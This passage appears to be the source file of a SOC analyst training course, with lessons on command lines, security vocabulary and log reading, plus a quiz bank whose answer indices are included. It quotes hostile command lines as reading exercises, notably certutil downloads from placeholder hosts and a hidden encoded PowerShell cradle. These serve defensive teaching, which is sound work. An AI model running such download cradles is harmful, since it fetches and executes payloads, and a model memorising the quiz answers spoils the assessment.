        md: `The **command line** (terminal, shell, console — the words overlap) is a text interface where you type a command and the machine answers. Point-and-click moves one hand; commands scale: they run on hundreds of machines at once, they repeat exactly, they can be scheduled for 3 a.m., and — the part that matters to you — **attackers use them for all the same reasons**. An attacker with one shell on one machine can command every machine in the estate; the telemetry of that activity lands in the logs you will read. Windows gives you **cmd.exe** (the old command interpreter) and **PowerShell** (the modern one — objects rather than text, and the one both defenders and attackers prefer). Linux and macOS give you **bash** (or a cousin). Open one now: Windows key, type \`powershell\`, Enter. Linux: any terminal app. The prompt appearing is a program waiting to serve you — and everything you type from here on has consequences.`,
      },
      {
        h: 'The core commands',
        md: `Learn these in both worlds — they cover 90% of daily navigation. **Where am I?** Windows \`cd\` (alone prints the current directory); Linux \`pwd\`. **What is here?** Windows \`dir\`; Linux \`ls -la\` (the -la adds hidden files and details). **Move:** \`cd Documents\` in both (Windows backslashes, Linux forward slashes — as in the OS lesson). **Read a file:** Windows \`type notes.txt\`; Linux \`cat notes.txt\`. **Who am I?** Windows \`whoami\`; Linux \`whoami\` and \`id\`. **What is running?** Windows \`tasklist\`; Linux \`ps aux\`. **What am I connected to?** Windows \`netstat -ano\`; Linux \`ss -tunap\`. Run each once on your own machine and read the output without judging it — you are learning the sound of normal. Two conventions unlock reading other people's commands: options modify behavior (\`-a\`, \`/a\`), and arguments name the target (the file, the directory). A command is a verb, options are adverbs, arguments are objects.`,
      },
      {
        h: 'Scripts: commands that travel',
        md: `A **script** is a text file of commands the interpreter executes in order — Windows batch files (\`.bat\`, \`.cmd\`), PowerShell scripts (\`.ps1\`), Linux shell scripts (\`.sh\`). Scripts are how administrators get their weekends back: backup scripts, cleanup scripts, report scripts. They are also — for exactly the same reasons — the most common attacker artifact: a script is trivially easy to write, trivially easy to email, executes real actions with full user authority, and reads like a document rather than a program. When you later read detection logic like "powershell.exe launched from Outlook.exe" or "wscript.exe executing a file from the Downloads folder", the underlying story is a script traveling where programs should not travel. This is why script files in document folders, temp directories and mail attachments are permanent fixtures of SOC work.`,
      },
      {
        h: 'Reading a command you did not write',
        md: `A real skill: someone hands you a command line from telemetry and you must say what it does. Take it apart left to right. \`powershell -enc <base64 blob>\` — PowerShell started with an **encoded command**: the -enc switch says "decode this blob and run it as commands." Legitimate administration uses it occasionally; malware uses it constantly to hide intent from casual reading. The counter-move is mechanical: decode and read (in the lab, safely). Take another: \`certutil -urlcache -f http://bad.example/payload.exe C:\\Users\\Public\\p.exe\` — certutil is a certificate tool that can also download files; this line fetches a program from a remote site and saves it into a public folder. Two honest reads: (1) each fragment is learnable — program name, switches, sources, destinations; (2) the composition — download plus save-to-disk plus odd folder — is the tell. You will build this muscle across the whole course; start now by treating every command line as a sentence with a verb and objects, never as noise.`,
      },
      {
        h: 'Practice safely',
        md: `The lab environment is the right place to practice; your daily-driver machine is not the place to paste commands from the Internet. Mindset rules that hold forever: **commands have consequences** — some are instant and irreversible (\`rm\`, formatting, deletion); **decode before you run** anything encoded, in the lab, never live; **read the line completely** before pressing Enter, especially the parts after the flags — the destination paths and URLs are where intent hides. In the Training Lab exercises for this lesson you will decode an encoded command, sort process lists, and pick the suspicious line out of a connection table — the three drills this foundation exists for.`,
      },
    ],
    tips: [
      'Read a command as a sentence: program (verb), switches (adverbs), arguments (objects). The URLs and destination paths carry the intent.',
      'powershell -enc means "decode and run" — treat every encoded command as readable material: decode it in the lab before judging it.',
      'Scripts are commands that travel. A .ps1 or .bat arriving by email or living in a Downloads folder is the classic attack artifact shape.',
      'Practice in the lab, not on production. rm and format are instant and unforgiving — there is no undo on the command line.',
      'Learn the output of tasklist, netstat and ps on a healthy machine first. You cannot spot abnormal until you know the sound of normal.',
    ],
    worked: {
      scenario: 'Defender XDR alerts on `powershell.exe -NoP -W Hidden -enc SQBFAFgA...` spawned by `explorer.exe` immediately after the user visited a fake browser CAPTCHA page.',
      steps: [
        { action: 'Never execute on a live host', detail: 'Treat every unknown command line as hostile text — decode offline using safe UTF-16LE Base64 decoding.' },
        { action: 'Read switches left to right', detail: '`-NoP` skips profiles, `-W Hidden` conceals the window, and `-enc` hides the payload from casual glances.' },
        { action: 'Verify execution outcome', detail: 'Check `PowerShell/Operational` Event ID 4104 (de-obfuscated script block), DNS/proxy requests, and child process writes.' },
      ],
      verdict: 'Suspected ClickFix interactive paste-and-run cradle (T1204.004). Isolate the workstation, decode the payload offline, and block the staging URL.',
    },
    practice: {
      guided: 'Explain in plain English what `Get-Process`, `grep -i failed`, and `sort | uniq -c | sort -rn` do without modifying system state.',
      challenge: 'Read `certutil -urlcache -f http://x.example/stage.exe C:\\Users\\Public\\s.exe` aloud as a verb-object sentence and name the next two logs to inspect.',
    },
    mistakes: [
      "Running unfamiliar attacker commands directly on your workstation to \"see what they do\" — always inspect or decode safely in an isolated sandbox.",
      "Closing PowerShell alerts with `-EncodedCommand` just because the base64 looks short — always decode the UTF-16LE payload before deciding.",
      "Forgetting that `grep`, `Get-Process`, and `netstat` are read-only checks; verify flags carefully before copying destructive commands into a shell.",
    ],
    takeaway: 'The command line scales: one typed line becomes fleet-wide automation — for defenders and attackers equally. Navigation, inspection and connection commands are your new native tongue; scripts make commands travel; encoded commands hide intent until decoded. Every line you will ever see in telemetry is a sentence you can learn to read. Practice in the lab, treat every command as consequential, and the terminal stops being intimidating and becomes the most honest instrument in the building.',
  },
  // ----------------------------------------------------------
  {
    id: 'm0-07', title: 'Introduction to cybersecurity: threats, vulnerabilities, controls and the defender mindset', mins: 14,
    objectives: [
      'Define threat, vulnerability, attack, risk and control — and use each term correctly.',
      'Explain why patching, MFA and backups are the three controls that defeat entire attack classes.',
      'Describe the defender mindset: assume breach, verify claims, evidence before verdicts.',
      'Distinguish the categories of security controls and where SOC work sits among them.',
      'Connect every concept to the job you are training for.',
    ],
    sections: [
      {
        h: 'The four words everything else hangs on',
        md: `**Threat** — who or what might attack: a criminal group selling access, a nation-state, an opportunistic hacker, a worm, an insider. **Vulnerability** — a weakness that makes an attack possible: unpatched software, a weak password, an exposed port, a persuadable human. **Attack** — the act of exploiting a vulnerability: delivering a phishing email that abuses trust, replaying a stolen password against a login that lacks MFA. **Control** — anything that reduces risk: a patch closes the vulnerability, MFA blunts the stolen password, a filter removes the email. **Risk** ties them together — informally, the likelihood a threat exploits a vulnerability times the impact if it does. (That expression is a useful back-of-envelope heuristic, not a universal formula — formal risk practice uses richer models and scales; you will meet those later.) The four-word loop — threat exploits vulnerability, control intervenes — is the grammar of every security conversation you will ever have. Say them precisely and you already sound like a professional; blur them and analysis collapses.`,
      },
      {
        h: 'Controls: the defender toolkit, organized',
        md: `Controls come in families. **Preventive** controls stop the bad thing from happening: patches, firewalls, MFA, door locks. **Detective** controls notice what already happened or is happening: logs, alerts, the SOC itself. **Corrective** controls fix after the fact: restore from backup, rebuild a machine, revoke sessions. **Deterrent** controls discourage (auditing, legal consequences), and **directive** controls instruct (policies, training). The SOC you are training to join is a **detective control par excellence** — and an early-response one. Two facts give this structure teeth. First, **controls layer** (defense in depth): a phishing email that beats the filter still meets MFA, and the stolen session still meets anomaly detection. Second, the three highest-value controls in the real world are almost embarrassingly simple: **patch promptly** (kills the exploit-a-known-vulnerability class), **enforce MFA** (kills the stolen-password class), and **keep tested backups** (turns ransomware from catastrophe into incident). Attackers route around complexity and trip over basics done consistently.`,
      },
      {
        h: 'The defender mindset',
        md: `Three habits separate professionals from alarm-raisers. **Assume breach**: operate as if the adversary is already inside somewhere, because statistically they sometimes are — so you hunt, monitor identities, and design containment that works mid-incident, not just perimeter defense. **Verify claims**: "the logon was successful" is a claim; the CEO "sent" that wire request is a claim; the caller "from IT" is a claim. Claims get corroborated through a second channel or a record — out-of-band verification is the professional reflex. **Evidence before verdicts**: the discipline of stating what you know, what you infer, and what remains unknown, in those words, every time. It is the difference between "user clicked phishing link" (a conclusion) and "mail telemetry shows the attachment was opened 40 seconds after delivery; what was entered into the page is not visible to us" (evidence and its limit). Senior analysts are senior largely because their sentences are built this way.`,
      },
      {
        h: 'Unusual is not automatically malicious',
        md: `The calibration habit starts here. Systems do odd things constantly: backup jobs at strange hours, scanning from the security team, a new marketing tool phoning home, a reboot loop from a bad driver, a pentest you were not told about (check the calendar, ask). The analyst's error modes run both directions — crying wolf burns trust and buries real signals in noise; dismissing unusual as benign misses the real thing. The professional path is the middle: **note the anomaly, ask what would explain it benignly, then look for evidence that confirms or kills that explanation.** That is the entire intellectual content of triage, compressed into one habit. The rest of this course is ammunition for it: what normal looks like on Windows, on the network, in identity systems, so that when the abnormal arrives you recognize it as a stranger, not as noise.`,
      },
    ],
    tips: [
      'Use the four words precisely: threat (who), vulnerability (weakness), attack (the act), control (the counter). Blurred vocabulary means blurred analysis.',
      'Patch, MFA, tested backups — the boring three defeat entire attack classes. Basics done consistently beat sophistication deployed occasionally.',
      'Verify claims through a second channel. The wire request "from the CEO", the caller "from IT" — corroborate before acting.',
      'State evidence, inference and unknowns as three separate things. That sentence structure is the profession.',
      'Unusual ≠ malicious, and normal-looking ≠ safe. The job is explaining the anomaly, not reacting to it.',
    ],
    worked: {
      scenario: 'An alert notes a user clicked a link in an external email. Five minutes later, Entra ID shows a valid login from an unusual IP. A teammate asks to close it as "user hacked."',
      steps: [
        { action: 'Separate Observed vs Inferred', detail: 'Observed: mail link click + unusual-IP sign-in. Inferred: probable AiTM credential/session theft.' },
        { action: 'State Unknowns explicitly', detail: 'Unknown: whether any inbox rule was created, whether files were downloaded, or whether the user was traveling.' },
        { action: 'Recommend layered controls', detail: 'Pair phishing-resistant MFA (FIDO2), conditional access, session revocation, and user verification out-of-band.' },
      ],
      verdict: 'Write the ticket in three clean blocks — OBSERVED, INFERRED, UNKNOWN — so L2 can immediately confirm or falsify the compromise without repeating work.',
    },
    practice: {
      guided: 'Rewrite "The laptop got ransomware from an email" into separate Observed, Inferred, and Unknown lines.',
      challenge: 'Match patching, phishing-resistant MFA, and immutable tested backups to the exact attack class each control mitigates best.',
    },
    mistakes: [
      "Writing verdicts as facts before separating Observed evidence, Inferred conclusions, and Unknown gaps.",
      "Calling every high-severity alert a confirmed breach — severity measures potential impact/queue priority, not proof of compromise.",
      "Ignoring business context and change windows, which drives alert fatigue by escalating authorized IT maintenance as incidents.",
    ],
    takeaway: 'Threats exploit vulnerabilities; controls intervene; risk is the conversation about how much of each to accept. The defender mindset — assume breach, verify claims, evidence before verdicts — is a set of habits you build now, not a title you earn later. And the calibration discipline (unusual is a question, not an answer) is what the entire rest of this course trains, module by module, artifact by artifact.',
  },
  // ----------------------------------------------------------
  {
    id: 'm0-08', title: 'Security events and telemetry: logs, alerts, incidents and IOCs — the raw material of SOC work', mins: 13,
    objectives: [
      'Explain what a log is, who writes it, and why every investigation starts there.',
      'Follow the pipeline from raw event to alert to incident — and say where an analyst adds judgment.',
      'Define IOC, TTP and false positive with correct usage.',
      'Read a one-line log record into its fields and say what each contributes.',
      'Preview the exact workflow of an L1 analyst on shift.',
    ],
    sections: [
      {
        h: 'Logs: the machine’s diary',
        md: `A **log** is a timestamped record some system writes when something happens: an operating system noting a logon, a web server noting a request, a firewall noting a blocked connection, an application noting an error. Logs are written by the millions, stored for a while, and mostly never read — until something needs explaining, at which point they are the only witness that never lies about what it saw (though they can be incomplete, and they can be deliberately deleted by an attacker with enough privilege — a fact you will treat as evidence in its own right). The format is usually one event per line with structured fields: **when** (timestamp — the anchor of every investigation), **who** (user, process, machine), **what** (the action), **outcome** (success or failure), and **where** (source and destination). Learn to read one line into those five buckets and logs stop being intimidating walls of text and become rows in the world's most honest diary.`,
      },
      {
        h: 'From event to alert to incident',
        md: `The pipeline has fixed stages, and knowing them tells you exactly where your judgment enters. **Events** — raw records, billions daily. **Detection** — a rule or model watches the event stream for patterns worth attention ("five failed logons then a success", "process spawned by Outlook"). When it matches, it raises an **alert** — a claim that something possibly bad happened, addressed to a human. **Triage** — the analyst (you) investigates the alert against logs and context and classifies it: true positive (real bad thing), false positive (detection misfired on legitimate activity), or benign (it happened, but it is authorized — a scheduled scan, a pentest). **Incident** — when a true positive is confirmed serious enough to warrant coordinated response, it becomes one, with containment, eradication, recovery and lessons learned. The critical insight: **detections are claims, not verdicts** — the entire reason the human job exists is that the pattern-matching layer generates both brilliant catches and constant noise, and telling them apart requires understanding the underlying systems. That understanding is what this course builds.`,
      },
      {
        h: 'IOCs and TTPs: how defenders share what they saw',
        md: `An **IOC** (indicator of compromise) is a concrete artifact associated with malicious activity: a malicious file's **hash** (a fingerprint of its exact bytes), a bad **domain** or **IP address**, a suspicious **URL**, a malware family's characteristic **registry key**. IOCs are cheap to collect, easy to search for fleet-wide ("did anyone touch this domain?"), and they age — attackers rotate infrastructure weekly, so yesterday's IOC may be silent tomorrow. A **TTP** (tactics, techniques and procedures) is the behavioral signature: how the actor operates — phishes for credentials, then replays them, then registers an OAuth app for persistence. TTPs age slowly because retraining people is harder than buying a new domain. The trade is real: IOCs give fast coverage with short shelf life; TTPs give durable coverage that demands deeper understanding to detect. **False positive**, meanwhile, is the third term you must wield exactly: the detection fired, the behavior was legitimate — a scheduled vulnerability scan tripping the "scanning" rule. FP volume is not noise to ignore; it is the tuning feedback that makes detections better.`,
      },
      {
        h: 'Reading your first log line',
        md: `Take a representative Windows security event — the successful logon (Event ID 4624, fully dissected in the OS module) — and read it into buckets now. \`2026-03-14 02:31:07 | EventID 4624 | Account: CORP\\jchen | LogonType 3 | Source: 10.1.4.88 | Process: NtLmSsp\`. When: 02:31 on a weekend. Who: account jchen in domain CORP. What: a network logon (type 3 — from over the network, not someone at the keyboard). From where: 10.1.4.88, an internal address. Outcome: success. Five buckets, one line — and already the analyst questions surface: does jchen work weekends? Is 10.1.4.88 their usual machine? Is 02:31 part of an automated pattern? You cannot answer yet — you do not know normal — and that is precisely the point of what comes next: the modules ahead teach you normal on Windows, on networks, in identity systems, until a stranger in the logs reads like a stranger in the room.`,
      },
    ],
    tips: [
      'Every log line answers when, who, what, outcome, where. Sort any record into those five buckets before interpreting it.',
      'Alerts are claims, not verdicts. The detection layer pattern-matches; the judgment about what actually happened is your contribution.',
      'IOCs age fast (infrastructure rotates); TTPs age slowly (behavior persists). Prioritize learning the behavior, search the artifact.',
      'A false positive is evidence the detection needs tuning, not garbage. FP analysis is how detection quality improves.',
      'Timestamps anchor everything. Before comparing two records, confirm they are in the same timezone — half of all "impossible" timing is clock skew.',
    ],
    worked: {
      scenario: 'A raw JSON SecurityEvent arrives: `EventID: 4625`, `TargetUserName: svc_backup`, `IpAddress: 10.10.22.19`, `LogonType: 3`, `SubStatus: 0xC000006A`.',
      steps: [
        { action: 'Bucket into 5W', detail: 'When (UTC), Who (`svc_backup` from `10.10.22.19`), What (`4625` failed network logon), Outcome (wrong password `0xC000006A`), Where (`WKSTN-HR-07`).' },
        { action: 'Distinguish Event vs Alert vs Incident', detail: 'One 4625 is a raw event; 80 in a minute becomes an alert; confirmed unauthorized password spraying becomes an incident.' },
        { action: 'Check benign explanations first', detail: 'Verify password-rotation tickets and scheduled jobs before paging IR — IOCs (`10.10.22.19`) age fast, TTPs (`T1110.003`) endure.' },
      ],
      verdict: 'Single event alone is insufficient to declare a breach — pivot across time and target count for `10.10.22.19` and confirm against change records.',
    },
    practice: {
      guided: 'Take any single line from a SIEM table and map every field to When, Who, What, Outcome, and Where.',
      challenge: 'Explain why closing a false positive with just "FP — benign" hurts next week\'s SOC shift, and write a two-sentence tuning note instead.',
    },
    mistakes: [
      "Confusing a False Positive (detection misfired on harmless behavior) with a Benign True Positive (rule correctly fired on authorized activity like a scheduled scan).",
      "Relying only on fragile IOCs (IPs/hashes) that attackers rotate in minutes instead of also writing durable behavioral detections for TTPs.",
      "Raising an incident ticket from a single alert without answering When, Who, What, Outcome, and Where from corroborated logs.",
    ],
    takeaway: 'Logs are the diary systems write about themselves, and investigations are the art of interrogating that diary. Events become alerts when detections claim relevance; alerts become your work when you classify them against evidence; true positives become incidents when they warrant response. IOCs are artifacts (fast, perishable), TTPs are behaviors (slow, durable), and the analyst is the judgment layer between pattern-matching and truth. Everything else in this course equips that judgment.',
  },
]

/** Server-side knowledge checks for the M0 lessons (answers never ship). */
export const M0_QUIZZES: QuizBankEntry[] = [
  {
    id: 'm0-01',
    questions: [
      {
        q: 'An analyst says "the malware left no file on disk but was clearly running." Which memory concept explains this?',
        options: [
          'Volatile RAM holds running code, allowing execution without a disk file',
          'NVMe storage runs faster than RAM, keeping hidden binaries off scanners',
          'The CPU executes payloads directly from SSD sectors without RAM loading',
          'Hardware SSD controllers automatically encrypt active OS process images',
        ],
        answer: 0,
        explain: 'A process runs from RAM — the file on disk is only the source it is loaded from. Fileless malware exists precisely because code can live and execute purely in memory, leaving storage clean. The other options confuse the memory/storage roles or invent properties that do not exist.',
        hint: 'Where does a running program actually live?',
      },
      {
        q: 'Why does rebooting a compromised machine risk destroying live forensic evidence?',
        options: [
          'Restarting permanently unlocks encrypted system drives for remote attackers',
          'Volatile RAM — holding live implants, sockets, and keys — clears on reboot',
          'Windows automatically truncates Security event logs during clean shutdowns',
          'Kernel protections refuse forensic imaging tools after an unclean restart',
        ],
        answer: 1,
        explain: 'RAM is volatile: its contents (live malware, encryption keys, injected code) vanish at restart. Disk evidence survives, but the live-memory picture does not. Saved logs live on disk and survive reboots; nothing "unlocks" the disk, and kernels do not block imaging after reboot.',
        hint: 'What disappears when the power cycles?',
      },
      {
        q: 'In host triage, what distinguishes a program on a workstation from a running process?',
        options: [
          'A program is a cloud SaaS workload; a process is any local endpoint binary',
          'A program runs strictly as SYSTEM; a process always belongs to a standard user',
          'A program is a stored executable file; a process is its active RAM instance',
          'Both words refer identically to one active PID registered by the OS kernel',
        ],
        answer: 2,
        explain: 'The program is the stored recipe (a file on disk); the process is the cooking — a running instance with its own memory space and PID. One program file can spawn many processes. The cloud/local and SYSTEM/user distinctions are invented; the terms are not synonyms.',
        hint: 'Recipe versus cooking.',
      },
      {
        q: 'Which description accurately defines an operating-system service during host analysis?',
        options: [
          'An interactive desktop program launched solely when a user clicks an icon',
          'A hidden system cache folder storing downloaded monthly OS patch packages',
          'A signed network adapter driver translating Ethernet frames into IP packets',
          'A background process started by the OS without needing an interactive logon',
        ],
        answer: 3,
        explain: 'Services are background processes the OS starts automatically and that run with no user session — which is exactly why attackers prize them for persistence. Clicked programs are user apps; update folders and drivers are distinct OS components.',
        hint: 'Think about what runs at 4 a.m. with nobody at the desk.',
      },
      {
        q: 'Which observation best illustrates the SOC rule "unusual is not automatically malicious"?',
        options: [
          'A scheduled nightly backup causing elevated disk I/O at 02:00 every night',
          'A binary named scvhost.exe launching unexpectedly from a user Temp directory',
          'A standard account added suddenly to Domain Admins at 03:12 with no ticket',
          'Hundreds of failed logons across accounts followed immediately by one success',
        ],
        answer: 0,
        explain: 'A nightly backup job is a benign scheduled explanation for odd-hour disk activity — an analyst must check the schedule before alarming. The other three are classic high-signal suspicious patterns: a masqueraded filename in a writable folder, unapproved privileged group change, and password spraying landing.',
        hint: 'Which one has a boring, scheduled explanation?',
      },
    ],
  },
  {
    id: 'm0-02',
    questions: [
      {
        q: 'Which reading accurately parses the Linux log path `/var/log/auth.log`?',
        options: [
          'Drive letter var, parent folder log, authentication file auth.log on disk',
          'From root `/`, descending into `var`, into `log`, to the file `auth.log`',
          'An HTTPS endpoint hosted locally by the authentication microservice daemon',
          'A Windows roaming user-profile directory belonging to service account `var`',
        ],
        answer: 1,
        explain: 'Linux paths start at the single root `/` and descend through directories: `var` (variable data), `log` (log files), then the file `auth.log`. There are no drive letters in Linux, it is not a URL, and Windows user profiles live under `C:\\Users`.',
        hint: 'It starts at the root and walks down.',
      },
      {
        q: 'An attacker holds administrator privileges on a machine. What does that mean for the investigation?',
        options: [
          'Access stays limited to files owned directly by that signed-in user profile',
          'Outbound activity stays restricted to browser traffic on standard TCP ports',
          'They can alter the host itself — including clearing or tampering with logs',
          'Investigators see unchanged risk because privileges affect apps, not logs',
        ],
        answer: 2,
        explain: 'Administrator/root authority reaches the whole machine: install persistence, alter any file, manage users, and — critically — tamper with or clear local audit logs. Missing log segments are therefore potential evidence of anti-forensics. Standard-user compromise is capped at that user\'s reach.',
        hint: 'What is the one thing an admin can remove that hurts you most?',
      },
      {
        q: 'Why do attackers favor services and scheduled tasks for endpoint persistence?',
        options: [
          'Both mechanisms are invisible to modern EDR agents and Windows event logging',
          'Both mechanisms automatically encrypt stored payload binaries before startup',
          'Both mechanisms execute solely after an interactive user clicks the desktop',
          'Both mechanisms survive system reboots and run with nobody logged in interactively',
        ],
        answer: 3,
        explain: 'Services and scheduled tasks are reboot-proof, no-user-required execution — ideal for a durable foothold. They are NOT invisible (EDR and Security/System logs watch them closely), they do not encrypt payloads automatically, and they specifically run without requiring clicks.',
        hint: 'What survives a restart?',
      },
      {
        q: 'A file named `chrome_update.ps1` sits in `C:\\Users\\jchen\\Downloads`. What makes it noteworthy?',
        options: [
          'A PowerShell script masquerading as an updater inside a user Downloads folder',
          'The `.ps1` file extension is prohibited from existing on managed Windows disks',
          'Windows NTFS permissions prevent user profile folders from saving script files',
          'Legitimate Google Chrome auto-updates routinely drop `.ps1` files in Downloads',
        ],
        answer: 0,
        explain: 'Scripts are "commands that travel," and one arriving in a user Downloads folder — masquerading as a routine updater — is a classic delivery artifact. `.ps1` files are legal, NTFS permits them in Downloads, and genuine Chrome updates never drop scripts into user Downloads.',
        hint: 'Where do programs live, and where do downloads land?',
      },
      {
        q: 'Case sensitivity differs between Windows and Linux. Which statement is accurate?',
        options: [
          'Both Windows and Linux treat `Report.xlsx` and `report.xlsx` as identical files',
          '`Report.xlsx` and `report.xlsx` are distinct on Linux, identical on Windows NTFS',
          'Both Windows and Linux treat `Report.xlsx` and `report.xlsx` as separate files',
          'Windows treats them as separate files while Linux merges both into one inode',
        ],
        answer: 1,
        explain: 'Linux (like Unix generally) is case-sensitive; Windows NTFS is typically case-insensitive while case-preserving. Mixing up the two breaks detections and file-path triage when moving between Windows endpoints and Linux servers.',
        hint: 'One of the two families cares about capitalization.',
      },
    ],
  },
  {
    id: 'm0-03',
    questions: [
      {
        q: 'Put the web conversation in order: what happens after you type a URL and press Enter?',
        options: [
          'TCP connection → DNS lookup → HTML render → HTTP request → HTTP response',
          'HTTP request → HTTP response → DNS lookup → TCP connection → HTML render',
          'DNS lookup → TCP connection → HTTP request → HTTP response → HTML render',
          'HTML render → HTTP request → DNS lookup → TCP connection → HTTP response',
        ],
        answer: 2,
        explain: 'The name must be resolved to an IP address before any connection is possible; the connection (TCP handshake, plus TLS for HTTPS) must exist before the request; the request precedes the response; and rendering happens last as content arrives.',
        hint: 'You cannot connect to a name you have not resolved.',
      },
      {
        q: 'What does the padlock icon in a modern browser actually prove to a user?',
        options: [
          'An independent security auditor verified the operator\'s corporate identity',
          'The visited domain matches the legitimate brand shown in the page heading',
          'The destination web page has been cleared of phishing and malware content',
          'The transport is encrypted with TLS — nothing about the site\'s trustworthiness',
        ],
        answer: 3,
        explain: 'The padlock means TLS encryption protects data in transit between browser and server. Domain-validated certificates are issued to anyone controlling the domain — including phishing operators. Encryption hides traffic from eavesdroppers; it never verifies legitimacy.',
        hint: 'Encryption answers "can others read this?" — not "who is this?"',
      },
      {
        q: 'A phishing site shows a valid padlock and a professional design. What is the cheapest reliable tell?',
        options: [
          'WHOIS shows the registered domain is only six days old with no company history',
          'The header logo appears slightly soft when zoomed past two hundred percent',
          'The footer omits clickable links to corporate social media profile accounts',
          'The background color shade differs slightly from the public brand style guide',
        ],
        answer: 0,
        explain: 'Domain age (via WHOIS/RDAP) is objective, cheap to check, and hard for the attacker to fake — phishing operators must continuously register fresh domains as old ones get blocked. Visual polish is trivial to copy with modern kits and LLMs.',
        hint: 'What cannot be faked retroactively?',
      },
      {
        q: 'What can a passive observer on the network still see when traffic uses HTTPS?',
        options: [
          'That host A talked to host B, timing, and byte volumes — without the payload',
          'Zero information at all — HTTPS renders every packet header wholly unreadable',
          'Full plaintext HTTP URLs, request headers, and submitted password parameters',
          'Only the destination IP address, with timing intervals and byte sizes hidden',
        ],
        answer: 0,
        explain: 'TLS encrypts application content, not network metadata: endpoints, timing, SNI (absent ECH), JA4 fingerprints, and byte volumes remain visible — enabling beacon and exfil detection without decryption. "Zero information" overstates TLS; plaintext passwords describe HTTP.',
        hint: 'Encryption hides the letter inside the envelope, not the envelope’s address.',
      },
      {
        q: 'Which statement accurately defines DNS during a security investigation?',
        options: [
          'A perimeter firewall blocking malicious external destinations automatically',
          'The directory translating domain names to IPs, leaving a log of lookups',
          'The cryptographic transport layer securing browser-to-server web payloads',
          'The store-and-forward protocol delivering email between mail relay hosts',
        ],
        answer: 1,
        explain: 'DNS is the name-to-IP directory — and because nearly every connection resolves a name first, DNS logs form a high-value diary of outbound intent. Blocking uses DNS security/RPZ on top of DNS; TLS encrypts web traffic; SMTP relays mail.',
        hint: 'Names for machines, addresses for routing.',
      },
    ],
  },
  {
    id: 'm0-04',
    questions: [
      {
        q: 'In the socket pair `203.0.113.7:445`, what does `445` identify?',
        options: [
          'The physical rack slot and building wing housing the destination host',
          'The protocol revision number assigned to the incoming IPv4 datagram',
          'The listening service port on that host — conventional Windows SMB',
          'The negotiated symmetric encryption key length protecting the session',
        ],
        answer: 2,
        explain: 'The IP address names the host; the port names the listening service on it. TCP/445 is the standard SMB (Windows file sharing) port — not a location, IP version, or encryption parameter.',
        hint: 'Street address and apartment number.',
      },
      {
        q: 'Which pair correctly matches an Ethernet switch and a router to their network roles?',
        options: [
          'Switch bridges separate subnets; router forwards frames inside one local LAN',
          'Both devices perform identical L3 routing separated only by link throughput',
          'Switch encrypts outbound Ethernet frames; router decrypts incoming sessions',
          'Switch connects devices within a LAN; router connects and routes across networks',
        ],
        answer: 3,
        explain: 'A switch forwards frames locally within a VLAN/LAN; a router connects distinct networks and chooses L3 paths between them (often performing NAT at the edge). Neither provides TLS encryption.',
        hint: 'One wires the floor; one owns the front door.',
      },
      {
        q: 'In a connection table line, one side shows an ephemeral port (e.g. `52341`) and the other shows `443`. What does that tell you?',
        options: [
          'The side using ephemeral port `52341` initiated the outbound connection',
          'The server listening on port `443` initiated the connection to the client',
          'The TCP handshake failed and the session is stuck waiting for final reset',
          'The two ports encode unique corporate tenant IDs assigned by the ISP router',
        ],
        answer: 0,
        explain: 'Clients pick a high-numbered ephemeral source port per outgoing connection, while servers listen on well-known service ports (`443`). The ephemeral side is the initiator. Connection state tracks teardown, and ports carry no tenant identity.',
        hint: 'Who asked, and who was listening?',
      },
      {
        q: 'Which observed traffic shape is the classic malware C2 check-in signature?',
        options: [
          'One workstation downloading a single large ISO archive in one short burst',
          'One host contacting one external address at regular, metronome-like intervals',
          'Dozens of employees streaming video conferences across business afternoons',
          'One host probing a hundred distinct internal addresses inside sixty seconds',
        ],
        answer: 1,
        explain: 'Beaconing is machine-scheduled: same destination, similar small sizes, regular intervals. Human traffic (downloads, video calls) is bursty and irregular; probing a hundred internal hosts inside a minute describes horizontal scanning, not C2 beaconing.',
        hint: 'Bursts are humans. What is a machine?',
      },
      {
        q: 'Why must you ask "which network recorded this?" before treating `192.168.1.24` as a specific machine?',
        options: [
          'That block is restricted exclusively to classified government lab subnets',
          'No physical workstation or router interface may hold an address in that block',
          'Private RFC 1918 space is reused across millions of separate internal LANs',
          'Standards mandate rotating private RFC 1918 addresses every five minutes',
        ],
        answer: 2,
        explain: '`192.168.0.0/16` is RFC 1918 private space reused in countless offices, branches, and homes worldwide — meaningful only inside the specific network (plus DHCP lease window) that observed it.',
        hint: 'Who else is using those numbers at home?',
      },
    ],
  },
  {
    id: 'm0-05',
    questions: [
      {
        q: 'A logon event shows success with MFA satisfied. What does that strictly prove?',
        options: [
          'Valid credentials and MFA passed — not necessarily by the rightful user',
          'The legitimate employee was physically seated at the managed corporate desk',
          'The signing-in account holds elevated administrator role memberships now',
          'The originating laptop is completely free of malware or stolen cookies',
        ],
        answer: 0,
        explain: 'Auth success proves checks were satisfied — stolen passwords, AiTM-replayed cookies, and MFA-fatigue approvals all log "success." It says nothing about physical presence, authorization level, or endpoint cleanliness.',
        hint: 'What does "valid credentials" really mean when credentials can be stolen?',
      },
      {
        q: 'Why is "revoke all sessions" the first containment move for identity compromise, before resetting the password?',
        options: [
          'Revoking active sessions also removes persistent malware dropped on endpoints',
          'Existing session tokens survive password resets until explicitly revoked',
          'Password resets always require multi-day executive steering-board approval',
          'Cloud identity platforms forbid session revocation, allowing password resets',
        ],
        answer: 1,
        explain: 'A stolen session/refresh token proves prior authentication and survives a password reset until explicitly revoked (or expired). Kill active sessions immediately, then rotate the password and audit grants. Session revocation does not remove endpoint malware.',
        hint: 'Which artifact actually keeps the attacker logged in?',
      },
      {
        q: 'When separating authentication from authorization, which question does authorization answer?',
        options: [
          'Which human or service principal is attempting to sign in right now?',
          'At what exact UTC timestamp did this identity last authenticate cleanly?',
          'Which resources, files, and actions is this verified identity allowed to use?',
          'Which internal IP addresses and hosts did this user access last week?',
        ],
        answer: 2,
        explain: 'Authorization answers "what may you do?" (permissions, roles, access). "Who are you?" is authentication; last-login timestamps and historical activity belong to accounting/auditing.',
        hint: 'Who versus may.',
      },
      {
        q: 'What security risk does the principle of least privilege directly minimize?',
        options: [
          'The total count of passwords employees must manage across daily SaaS apps',
          'Annual enterprise software seat-licensing expenditure across departments',
          'Daily SIEM ingestion storage footprint consumed by Security event logs',
          'Blast radius — how far damage spreads if any single identity is compromised',
        ],
        answer: 3,
        explain: 'Least privilege caps every identity to the minimum permissions its job requires, bounding the blast radius whenever an account or token is stolen. It is damage containment by design.',
        hint: 'If this account is stolen, how big is the fire?',
      },
      {
        q: 'One source IP generates 500 failed logons across 500 distinct accounts in ten minutes, then one success. What is the most likely story?',
        options: [
